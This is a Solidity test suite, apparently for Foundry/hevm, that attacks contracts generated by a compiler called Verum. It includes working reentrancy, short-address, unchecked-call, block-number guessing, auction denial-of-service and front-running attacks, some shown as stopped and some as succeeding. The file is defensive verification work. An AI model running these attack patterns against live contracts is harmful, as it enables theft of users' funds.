// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.26;

// Attacks on the Solidity that Verum emits for the ports. Those named
// `stopped` support the outcome "impossible"; those named `works` show that a
// mistake that Verum accepts is real.

interface Vm {
    function deal(address who, uint256 balance) external;
    function prank(address sender) external;
    function roll(uint256 blockNumber) external;
    function getCode(string calldata artifact) external view returns (bytes memory);
}

// Calls again whenever it is paid.
contract Reenter {
    address target;
    bytes data;
    uint256 public again;

    function aim(address target_, bytes calldata data_) external {
        (target, data) = (target_, data_);
    }

    function run(address to, uint256 value, bytes calldata call_) external returns (bool ok) {
        (ok,) = to.call{value: value}(call_);
    }

    receive() external payable {
        (bool ok,) = target.call(data);
        if (ok) again++;
        // Fails with it, as a caller that insists would.
        require(ok, "no second payment");
    }
}

contract Refuse {
    function bid(address to, uint256 value) external returns (bool ok) {
        (ok,) = to.call{value: value}(abi.encodeWithSignature("Bidder_bid(uint256)", value));
    }
}

contract Failing {
    function giveBlockReward() external pure {
        revert("no reward");
    }
}

contract Working {
    uint256 public n;

    function giveBlockReward() external {
        n++;
    }
}

contract AttacksTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VICTIM = address(0xB0B);

    receive() external payable {}

    function deploy(string memory name, uint256 value, bytes memory args) internal returns (address a) {
        bytes memory code = abi.encodePacked(vm.getCode(string.concat(name, ".sol:ReachContract")), args);
        assembly {
            a := create(value, add(code, 32), mload(code))
        }
        require(a != address(0), "deploy");
    }

    function call(address a, uint256 value, bytes memory data) internal returns (bool ok) {
        (ok,) = a.call{value: value}(data);
    }

    function test_private_eth_cell_reentrancy_stopped() public {
        address a = deploy("reentrancy-private_eth_cell", 0, abi.encode(0, 1));
        vm.deal(VICTIM, 10 ether);
        vm.prank(VICTIM);
        require(call(a, 10 ether, abi.encodeWithSignature("Holder_deposit(uint256)", 10 ether)), "deposit");
        Reenter r = new Reenter();
        vm.deal(address(r), 1 ether);
        bytes memory collect = abi.encodeWithSignature("Holder_collect(uint256)", 1 ether);
        r.aim(a, collect);
        require(r.run(a, 1 ether, abi.encodeWithSignature("Holder_deposit(uint256)", 1 ether)), "deposit");
        require(!r.run(a, 0, collect), "the attack went through");
        require(r.again() == 0 && a.balance == 11 ether, "money is gone");
        // An honest holder is paid.
        vm.prank(VICTIM);
        require(call(a, 0, abi.encodeWithSignature("Holder_collect(uint256)", 10 ether)), "collect");
        require(VICTIM.balance == 10 ether, "not paid");
    }

    // The holder is also the owner here, or it could not call again.
    function test_token_bank_reentrancy_stopped() public {
        address a = deploy("reentrancy-token_bank", 0, abi.encode(0));
        vm.deal(VICTIM, 10 ether);
        vm.prank(VICTIM);
        require(call(a, 10 ether, abi.encodeWithSignature("Holder_deposit(uint256)", 10 ether)), "deposit");
        Reenter r = new Reenter();
        vm.deal(address(r), 2 ether);
        bytes memory pay = abi.encodeWithSignature("Admin_withdrawToHolder(address,uint256)", address(r), 2 ether);
        r.aim(a, pay);
        require(r.run(a, 2 ether, abi.encodeWithSignature("Holder_deposit(uint256)", 2 ether)), "deposit");
        require(call(a, 0, abi.encodeWithSignature("Admin_changeOwner(address)", address(r))), "change");
        require(r.run(a, 0, abi.encodeWithSignature("Admin_confirmOwner()")), "confirm");
        require(!r.run(a, 0, pay), "the attack went through");
        require(r.again() == 0 && a.balance == 12 ether, "money is gone");
        // An honest holder is paid.
        require(r.run(a, 0, abi.encodeWithSignature("Admin_withdrawToHolder(address,uint256)", VICTIM, 10 ether)), "pay");
        require(VICTIM.balance == 10 ether, "not paid");
    }

    function test_short_address_stopped() public {
        address a = deploy("short_addresses-token", 0, abi.encode(0));
        bytes memory data = abi.encodeWithSignature("Holder_sendCoin(address,uint256)", address(0x1200), 1);
        require(call(a, 0, data), "a whole call");
        assembly {
            mstore(data, sub(mload(data), 1))
        }
        require(!call(a, 0, data), "a short call was accepted");
    }

    function test_unchecked_call_stopped() public {
        Working w = new Working();
        bytes memory make = abi.encodeWithSignature("Anyone_makeReward()");
        require(call(deploy("unchecked_low_level_calls-block_reward", 0, abi.encode(0, address(w))), 0, make), "call");
        require(w.n() == 1, "not called");
        address a = deploy("unchecked_low_level_calls-block_reward", 0, abi.encode(0, address(new Failing())));
        require(!call(a, 0, make), "a failure was ignored");
    }

    // The answer is the block of the deployment, modulo 256.
    function test_guess_works() public {
        vm.roll(1_000_007);
        address a = deploy("bad_randomness-guess", 1 ether, abi.encode(0));
        // The host starts the game later, which does not change the answer.
        vm.roll(1_000_050);
        require(call(a, 0, abi.encodeWithSignature("_reachp_1((uint256))", 0)), "start");
        uint256 before = address(this).balance;
        require(call(a, 1 ether, abi.encodeWithSignature("Player_guess(uint256)", uint256(1_000_007) % 256)), "guess");
        require(address(this).balance == before + 1 ether, "did not win");
    }

    function test_auction_denial_works() public {
        address a = deploy("denial_of_service-auction", 0, abi.encode(0));
        Refuse r = new Refuse();
        vm.deal(address(r), 1 ether);
        require(r.bid(a, 1 ether), "first bid");
        require(!call(a, 5 ether, abi.encodeWithSignature("Bidder_bid(uint256)", 5 ether)), "a higher bid was accepted");
    }

    function test_lowered_reward_works() public {
        address a = deploy("front_running-reward", 0, abi.encode(0));
        require(call(a, 5 ether, abi.encodeWithSignature("Anyone_setReward(uint256)", 5 ether)), "set");
        // The victim's claim is on its way, and this overtakes it.
        require(call(a, 0, abi.encodeWithSignature("Anyone_setReward(uint256)", 0)), "lower");
        vm.prank(VICTIM);
        require(call(a, 0, abi.encodeWithSignature("Anyone_claimReward(uint256)", 1)), "claim");
        require(VICTIM.balance == 0, "paid");
    }

    function test_double_allowance_works() public {
        address a = deploy("front_running-erc20", 0, abi.encode(0, 1000));
        address spender = address(0x5E11);
        require(call(a, 0, abi.encodeWithSignature("Holder_approve(address,uint256)", spender, 100)), "approve");
        bytes memory take = abi.encodeWithSignature("Holder_transferFrom(address,address,uint256)", address(this), spender, 100);
        // The owner changes 100 to 100 again, meaning 100 in all.
        vm.prank(spender);
        require(call(a, 0, take), "first");
        require(call(a, 0, abi.encodeWithSignature("Holder_approve(address,uint256)", spender, 100)), "again");
        vm.prank(spender);
        require(call(a, 0, take), "second");
    }
}
